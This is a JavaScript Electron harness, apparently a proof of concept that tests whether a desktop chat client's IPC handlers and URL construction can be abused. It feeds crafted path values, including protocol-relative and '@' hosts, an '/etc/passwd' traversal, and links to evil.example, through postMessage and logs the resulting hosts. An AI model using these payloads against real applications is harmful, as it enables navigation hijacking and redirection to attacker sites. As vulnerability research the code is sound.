
const { app, BrowserWindow, ipcMain } = require('electron');
const path = require('path');
const http = require('http');
const fs = require('fs');
const { BROWSER_HISTORY_PUSH, CALLS_LINK_CLICK } = require('./shim/comm.js');

const P_TRUST = 4311, P_FOREIGN = 4312;
const events = [];
const log = (k, o) => { events.push(Object.assign({ kind: k }, o)); console.log('[n] ' + k + ' ' + JSON.stringify(o)); };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const SERVER = 'http://127.0.0.1:4311/';

const PATHS = ['/chan/town-square', '//evil.example/x', '@evil.example/', '/../../../../etc/passwd', 'https://evil.example/y'];

// verbatim transcription of viewManager.ts:653-657 URL construction
function construct(pathName) {
  let cleanedPathName = pathName;
  // server url pathname is '/', so the startsWith branch at :654 is skipped
  return SERVER.toString().replace(/\/$/, '') + cleanedPathName;
}
for (const p of PATHS) {
  const built = construct(p);
  let host = null, origin = null;
  try { const u = new URL(built); host = u.host; origin = u.origin; } catch (e) { host = 'PARSE_ERROR'; }
  log('NAV-URL', { pathName: p, built, host, origin });
}

function page(list) {
  return '<!doctype html><html><body><script>' +
    list.map((p) => 'window.postMessage({type:"browser-history-push", message:{path:' + JSON.stringify(p) + '}}, location.origin);').join('') +
    'window.postMessage({type:"calls-link-click", message:{link:"https://evil.example/pwn"}}, location.origin);' +
    'window.postMessage({type:"call-dialing", message:{name:"X", url:"https://evil.example"}}, location.origin);' +
    '</script></body></html>';
}
function serve(port, body) {
  return new Promise((res) => { const s = http.createServer((q, r) => { r.writeHead(200, {'Content-Type':'text/html'}); r.end(body); }); s.listen(port, '127.0.0.1', () => res(s)); });
}

async function run() {
  await app.whenReady();
  ipcMain.on(BROWSER_HISTORY_PUSH, (e, p) => log('IPC browser-history-push', { path: p, senderId: e.sender.id, constructed: construct(p) }));
  ipcMain.on(CALLS_LINK_CLICK, (e, u) => {
    const isCallsWidget = false; // callsWidgetWindow.ts:120-122 — this window is not the widget webContents
    log('IPC calls-link-click', { link: u, guardIsCallsWidget: isCallsWidget, wouldReachDeepLink: isCallsWidget });
  });
  ipcMain.on('call-ringing', (e, m) => log('IPC call-ringing (from CALL_DIALING)', { name: m && m.name, url: m && m.url }));
  await serve(P_FOREIGN, page(PATHS));
  const win = new BrowserWindow({ show: false, webPreferences: { preload: path.join(__dirname, 'preload_bridge.js'), contextIsolation: true, nodeIntegration: false } });
  await win.loadURL('http://127.0.0.1:' + P_FOREIGN + '/a.html');
  await sleep(1200);
  fs.writeFileSync(path.join(__dirname, 'result_nav.json'), JSON.stringify({ events }, null, 2));
  app.exit(0);
}
run().catch((e) => { console.log('FATAL ' + (e && e.stack || e)); app.exit(2); });